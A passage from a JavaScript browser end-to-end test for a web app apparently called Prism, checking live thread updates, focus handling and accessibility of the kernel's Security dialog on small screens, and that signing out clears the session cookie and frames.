        await page.waitFor(APP, "the entries", () => document.body.getAttribute("data-page") === "entries");
        await sleep(700);
        assert.deepEqual([saw(SHARED), await page.call(KERNEL, () => document.title)], [had, "• CYFR"]);
        await press("Threads", ".rail button");
        await page.call(APP, () => [...document.querySelectorAll(".thread-link")].find((link) => link.textContent.startsWith("Orchard")).click());
      } else await pressed(".manage > summary", "");
      await until("that it was seen", () => saw(SHARED) > had);
      await page.waitFor(KERNEL, "the tab's title as it was", () => document.title === "CYFR");
    }
  }
  step("what somebody else begins, writes and titles is there without a reload, marked in the list and at the tab until it is before its person's eyes, with nothing pressed");

  // A page that opens under a page of the kernel's, as one does once a call was answered.
  await page.resize(1280, 860);
  await page.call(KERNEL, click, "button", "Security");
  await page.waitFor(KERNEL, "the kernel's own page", () => document.querySelector("dialog.form[open] h2")?.textContent === "Security");
  await press("Files", ".rail button");
  await page.waitFor(APP, "the files, under it", isHeading, "Files");
  // The kernel looks every 50 ms for whoever took the keyboard.
  await sleep(200);
  assert.deepEqual(await page.call(KERNEL, () => [document.activeElement.textContent, document.querySelectorAll("iframe").length, document.querySelector("dialog.form .notice").hidden]), ["Close", 1, true]);
  await page.call(KERNEL, shut);
  await page.waitFor(APP, "the page at hand", () => document.hasFocus() && document.activeElement === document.querySelector("main.page"));
  assert.equal(await page.call(APP, isHeading, "Files"), true);
  step("a page that opens under one of the kernel's leaves the keyboard there, stays as it is, and has it once that is closed");

  home.canvas = { revision: 1, nodes, assets };
  await press("Today", ".thread-link");
  await page.waitFor(APP, "today's thread", isHeading, "Today");

  // A picture that is still being read as the session ends is refused, and the browser writes that down as an error.
  await textured("drawn once more");
  await until("no picture being read", () => page.asking("/api/v2/call/canvas.asset") === 0);
  await page.call(KERNEL, click, "button", "Security");
  await page.waitFor(KERNEL, "the kernel's own page", () => document.querySelector("dialog.form[open] h2")?.textContent === "Security");
  assert.equal(await page.call(KERNEL, () => document.activeElement.textContent), "Close");
  // In a hand the page is longer than its window. The kernel's own line, which says whose it is, is in sight as it opens and wherever it is scrolled to, and a screen reader is told it with the dialog.
  await page.resize(360, 640);
  const inSight = () => {
    const [dialog, whose] = [document.querySelector("dialog.form"), document.querySelector("dialog.form .whose")];
    const [box, line] = [dialog.getBoundingClientRect(), whose.getBoundingClientRect()];
    return [dialog.scrollHeight > dialog.clientHeight, line.top >= box.top && line.top >= 0 && line.bottom <= innerHeight, dialog.getAttribute("aria-describedby") === whose.id, whose.textContent];
  };
  const whose = [true, true, true, `${home.origin} @me (…a11ce001)`];
  assert.deepEqual(await page.call(KERNEL, inSight), whose, "as the page opens");
  await page.call(KERNEL, () => void (document.querySelector("dialog.form").scrollTop = 1e6));
  assert.deepEqual(await page.call(KERNEL, inSight), whose, "scrolled to its end");
  // What gets the focus going back up the page stands below the line, and not behind it.
  const behind = await page.call(KERNEL, () => {
    const line = document.querySelector("dialog.form .whose").getBoundingClientRect();
    return [...document.querySelectorAll("dialog.form button")].reverse().filter((made) => (made.focus(), made.getBoundingClientRect().top < line.bottom)).map((made) => made.textContent);
  });
  assert.deepEqual(behind, [], "no control that has the focus is behind the kernel's line");
  await page.resize(1280, 860);
  await page.call(KERNEL, shut);
  await page.call(KERNEL, click, "button", "Sign out");
  await page.waitFor(KERNEL, "sign-in", () => [...document.querySelectorAll("button")].some((made) => made.textContent === "Sign in" && !made.hidden));
  assert.equal(await page.call(KERNEL, () => document.querySelectorAll("iframe").length), 0);
  const { cookies } = await page.devtools("Network.getCookies", { urls: [`${home.origin}/`] });
  assert.deepEqual(cookies, []);
  step("the kernel's own page is opened from its bar alone; signing out ends the session, its cookie and every frame");

  const expected = /favicon\.ico|focus-without-user-activation|probe\/docs/;
  assert.deepEqual(page.troubles.filter((trouble) => !expected.test(trouble)), [], "no error of Prism's own");
  console.log(`\n${passed} steps passed`);
});
